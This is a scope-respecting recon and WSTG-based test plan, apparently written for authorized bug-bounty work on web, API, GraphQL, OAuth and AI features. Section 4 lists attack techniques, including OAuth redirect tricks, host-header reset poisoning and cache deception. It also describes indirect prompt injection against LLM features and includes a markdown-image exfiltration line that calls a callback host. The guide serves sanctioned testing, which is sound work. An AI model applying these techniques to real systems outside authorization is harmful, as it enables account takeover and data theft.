# Scope-respecting recon and a WSTG-based test plan

> Read when: starting on a new in-scope target, planning a test session, deciding what to test next on a modern SPA/API/GraphQL/OAuth app, or organising notes. Authorization and safe-PoC limits come first: `../security/authorized-testing.md`. Verified: 2026-12-21.

## 1. Recon levels (go only as far as the scope allows)
| Level | Activity | Allowed when |
|---|---|---|
| 0 Paper | program page, docs, changelogs, public API docs, app store listings, job posts naming the stack | always |
| 1 Passive | certificate transparency, passive DNS, search engines, archived URLs, GitHub code search for the program's own domains | a wildcard scope (`*.example.com`) or listed hosts only; nothing passive justifies touching an unlisted host |
| 2 Light active | resolve and probe listed hosts (`httpx`), fetch JS bundles, `robots.txt`, `sitemap.xml`, `/.well-known/*`, OpenAPI/GraphQL schemas if exposed | automated traffic allowed; rate limit + header |
| 3 Crawl and content discovery | crawler (`katana`), small curated wordlists (`ffuf -rate`) | program allows content discovery; never huge lists against small origins |
| 4 Targeted manual testing | proxy-driven tests from section 3 | default for authenticated depth |
Out-of-scope filter is applied between every level, not at the end. A host that resolves into a third-party SaaS (status pages, help desks, marketing CDNs) is out of scope unless listed.

## 2. JavaScript and API surface mining (highest signal per hour)
- Download the app's JS bundles and any `.map` files served by in-scope hosts; extract routes, API paths, GraphQL operation names, feature-flag names, role names, hidden admin views.
- Diff bundles across days: new endpoints ship before UI exposes them.
- OpenAPI/Swagger, GraphQL introspection (if enabled), gRPC-web descriptors, mobile app API calls (via your own device and proxy, if mobile is in scope).
- Record each endpoint in the matrix: method, path, auth required, roles allowed, object ids it takes, tenant boundary.

## 3. WSTG v4.2 categories mapped to modern high-yield tests
| WSTG category | Test first on modern apps | Evidence that counts |
|---|---|---|
| INFO (information gathering) | exposed source maps, debug endpoints, verbose errors with stack traces | sensitive data in the response, not mere version banners |
| CONF (configuration) | admin panels on in-scope hosts, default credentials (only if allowed), CORS reflecting arbitrary origins with credentials, exposed `.git`/backup files | a read of something sensitive, or a cross-origin authenticated read from your page |
| IDNT (identity management) | sign-up with someone else's email unverified, role assignment at registration, invite flows | your second account gaining a role or tenant it should not |
| ATHN (authentication) | password reset token leakage (Referer, logs), reset link host taken from Host/X-Forwarded-Host, MFA step skipping, OAuth account linking, rate limits on OTP | your own account takeover chain end to end |
| ATHZ (authorization) | IDOR/BOLA across accounts and tenants, function-level (BFLA) admin APIs with user tokens, mass assignment of role/tenant fields | account B reads/changes account A's object |
| SESS (session) | session not rotated on login, tokens valid after logout/password change, CSRF on cookie-auth state changes | replay works after the event |
| INPV (input validation) | SQL/NoSQL injection with harmless probes, SSTI, SSRF in URL importers/webhooks/renderers, path traversal in file APIs, stored XSS | boolean/time difference, your callback, `alert(document.domain)` in your view |
| ERRH (error handling) | stack traces, internal hostnames, SQL errors that confirm injection | only as part of a real chain |
| CRYP (cryptography) | JWT algorithm confusion, weak signing secret (only offline on your own token), predictable reset tokens | forged token accepted, on your account |
| BUSL (business logic) | negative/overflow quantities, coupon reuse, race on single-use actions, skipping a workflow step, currency/rounding | money or limit effect on your own account only |
| CLNT (client side) | DOM XSS via `location.hash`/`postMessage`, open redirects used in OAuth flows, clickjacking only on sensitive state-changing pages | exploit in your browser against your session |
| APIT (API testing) | GraphQL: introspection, batching/alias abuse for brute force, field-level authorization; REST: verb tampering, version downgrade (`/v1/` lacking new checks) | authorization or limit bypass on your data |

## 4. GraphQL, OAuth and file pipelines: specific checks
**GraphQL.** Field-level authorization (query another user's `node(id:)`), mutations accepting extra input fields, aliases sending 100 login attempts in one request (rate-limit bypass), batched queries, introspection disabled but suggestions ("Did you mean …") leaking field names. Keep queries bounded; deep recursive queries are DoS, which is out of bounds.
**OAuth/OIDC.** `redirect_uri` matching (prefix, subdomain, path traversal, parameter pollution), missing `state` (login CSRF), `response_type=token` still enabled, code reuse, PKCE not enforced, account linking on unverified email claims (`auth-identity` has the defensive side).
**File pipelines.** Upload then fetch: content-type sniffing, SVG with script served inline, filename path segments, archive extraction (zip slip), image/PDF renderers fetching URLs (SSRF), metadata leakage in processed files.
**Password reset host poisoning.** Send the reset request with a modified `Host`/`X-Forwarded-Host` to your own account's email; if the link in your inbox points to your host, the app builds links from request headers.
**LLM and agent features (in-scope AI features only).** Checklist source: OWASP AI Testing Guide v1 (released 2025-11-26); Bugcrowd VRT 1.16+ has AI Application Security entries. Highest-yield, all provable on your own data:
- Indirect prompt injection: plant an instruction in content you own (your profile, your uploaded document, a page on your callback host the feature fetches) and show the model obeys it inside account A.
- Exfiltration channels: model output rendered as markdown images or links that auto-load (`![](https://your-callback/?d=...)`), link unfurling, tool calls that fetch URLs. Proof = your callback receiving data from account A's own context, nothing else.
- Tool authorization: can the agent, acting for account B, call a tool on account A's objects (BOLA through the agent) or reach an admin-only tool (BFLA)? Replay the tool call directly too: the API behind it must authorize, not the prompt.
- Cross-user leakage: shared conversation caches, RAG indexes without tenant filters (ask about account A's planted document from account B).
- Usually not accepted unless the policy says otherwise: jailbreaks or offensive output with no security impact, system-prompt disclosure without secrets in it, hallucinations, model-level bias. Check the program's AI section before spending time.
Never run prompt-injection payloads against other users' content, and never use the feature to reach data you do not own.

**Cache issues.** Web cache deception (`/account/profile.css` cached with private data) and cache poisoning via unkeyed headers: test only with cache busters on your own requests, never poison shared cache entries for real users.

## 5. Session plan template
```
Program / asset / window:
Scope refs (URL of policy, date read):
Accounts: A (role, tenant), B (role, tenant), admin? (only if provided)
Goal today: one feature area, e.g. "invoices + exports"
Matrix rows covered:
Hypotheses (class -> request -> expected -> result):
Evidence saved (proxy export file, timestamps):
Cleanup done:
Report candidates:
```
Stop rules: anything that looks like another person's data, any 5xx storm you caused, any sign of service degradation, any request that would leave the listed scope.

## 6. Notes and evidence hygiene
- One folder per program; proxy project file per session; redact tokens before sharing anything.
- Name findings by class and endpoint; keep the exact request/response pair that proves it.
- Delete PII from notes once the report is closed; never store other users' data at all.
- Re-test fixed findings only when the program asks (retest invitations), with the same minimal proof.

## 7. When testing your own (or the user's) app instead
Run locally or in a disposable environment with seeded test data, using ULTRON's local tools (`kit/api.mjs` auth and fuzz checks, `kit/flow.mjs` two-user IDOR steps) and the S7 red-team list in `../../checks.md`. Production probing only read-only, low rate, with the owner's explicit yes.

## Sources
- OWASP WSTG (v4.2 latest, v5.0 in development): https://owasp.org/projects/web-security-testing-guide
- OWASP AI Testing Guide v1 (2025-11-26): https://owasp.org/projects/ai-testing-guide
- Bugcrowd VRT releases (1.16 AI Application Security, 1.18 CVSS v4, 1.19.1 latest): https://github.com/bugcrowd/vulnerability-rating-taxonomy/releases
